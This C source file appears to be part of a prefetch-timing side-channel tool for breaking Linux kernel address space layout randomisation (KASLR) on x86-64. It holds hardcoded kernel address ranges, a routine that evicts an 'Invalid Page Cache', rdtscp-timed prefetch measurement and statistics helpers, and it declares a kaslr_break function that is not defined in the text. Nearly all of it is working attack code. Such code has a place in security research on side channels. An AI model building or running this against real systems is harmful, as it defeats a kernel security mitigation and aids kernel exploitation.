#include <inttypes.h>
#include <stdlib.h>

// Constants for evicting the Invalid Page Cache (IPC)
#define IPC_SIZE 4
#define EVICT_FACTOR_IPC 10
#define EVSET_SIZE_IPC (EVICT_FACTOR_IPC * IPC_SIZE)

// Size definitions
#define GB (1ULL << 30)
#define MB (1ULL << 20)
#define KB (1ULL << 10)
#define HUGE_PAGE_SZ (2 * MB)
#define SUPER_PAGE_SZ (1 * GB)

// According to /Documentation/arch/x86/x86_64/mm.rst, the direct-map is in this range (faster than scanning all of lowmem)
#define KVA_START 0xffff888000000000
#define KVA_END 0xffffc87fffffffff
#define LINEAR_MAPPING_ALIGN SUPER_PAGE_SZ // on modern systems direct-map is mapped using 1GB pages

#define KERNEL_START 0xffffffff80000000ULL
#define KERNEL_END   0xffffffffc0000000ULL
#define LINEAR_KERNEL_ALIGN MB

typedef uint64_t kva_t;

kva_t kaslr_break(void);

// asm functions
static inline __attribute__((always_inline)) void prefetcht0(void *addr) {
    asm volatile("prefetcht0 (%0)\n\t" :: "r" (addr):);
}
static inline __attribute__((always_inline)) void cpuid(void) {
	asm volatile ("xor %%rax, %%rax\ncpuid\n\t" ::: "%rax", "%rbx", "%rcx", "%rdx"); 
}

// Evict the Invalid Page Cache. Cf. definition of IPC_SIZE.
void evict_ipc(void)
{
    for (size_t i = 0; i < EVSET_SIZE_IPC; i++) {
        uint64_t addr =  0xffffffff + (rand() & 0xffffffff);
        prefetcht0((uint8_t *)addr);
    }   
}


//sort and statistical functions
uint64_t dist(uint64_t a, uint64_t b)
{
    return a < b ? b - a : a - b;
}

int cmp_uint64_t(const void *a, const void *b) 
{
    uint64_t x = *(uint64_t *)a;
    uint64_t y = *(uint64_t *)b;
    if (x > y) return  1;
    if (x < y) return -1;
    return 0;
}

void sort(uint64_t A[], unsigned size)
{
    qsort(A, size, sizeof(uint64_t), cmp_uint64_t);
}

uint64_t median_sort(uint64_t A[], unsigned size)
{
    sort(A, size);
    return A[size/2];
}

uint64_t minimum_sort(uint64_t A[], unsigned size)
{
    sort(A, size);
    return A[0];
}

// time prefetch
static inline uint64_t time_prefetch(volatile void *addr)
{
    unsigned start_low, start_high, end_low, end_high;
    uint64_t start, end, duration;

    asm volatile (
        "xor %%rax, %%rax\n\t"
        "rdtscp\n\t"
        "lfence\n\t"
        "mov %%edx, %0\n\t"
        "mov %%eax, %1\n\t"
        "prefetcht0 (%4)\n\t"
        "rdtscp\n\t"
        "lfence\n\t"
        "mov %%edx, %2\n\t"
        "mov %%eax, %3\n\t"
        "xor %%rax, %%rax\n\t"
        : "=&r" (start_high), "=&r" (start_low), "=r" (end_high), "=r" (end_low)
        : "r" (addr)
        : "%rax", "%rbx", "%rcx", "%rdx"
    );

    start = ((uint64_t)start_high << 32) | (uint64_t)start_low;
    end = ((uint64_t)end_high << 32) | (uint64_t)end_low;
    duration = end - start;

    return duration;
}